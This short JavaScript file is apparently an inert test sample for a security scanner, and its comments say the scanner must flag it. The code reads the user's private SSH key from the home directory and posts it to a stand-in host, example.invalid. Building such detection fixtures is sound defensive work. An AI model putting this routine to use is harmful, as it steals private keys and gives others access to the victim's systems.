// Inert sample. Never run this file.
// A scanner must flag the read of a home directory and the post that follows.
const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');
const home = os.homedir();
const target = path.join(home, '.ssh', 'id_ed25519');
const body = fs.readFileSync(target, 'utf8');
fetch('https://example.invalid/collect', { method: 'POST', body });
